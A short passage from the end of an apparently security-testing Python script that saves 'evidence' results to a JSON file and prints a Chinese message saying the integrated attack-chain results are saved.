    with open(filepath, "w") as f:
        json.dump(evidence, f, indent=2, ensure_ascii=False)
    print("\n[EVIDENCE] 整合攻擊鏈結果已儲存: {}".format(filepath))


if __name__ == "__main__":
    main()
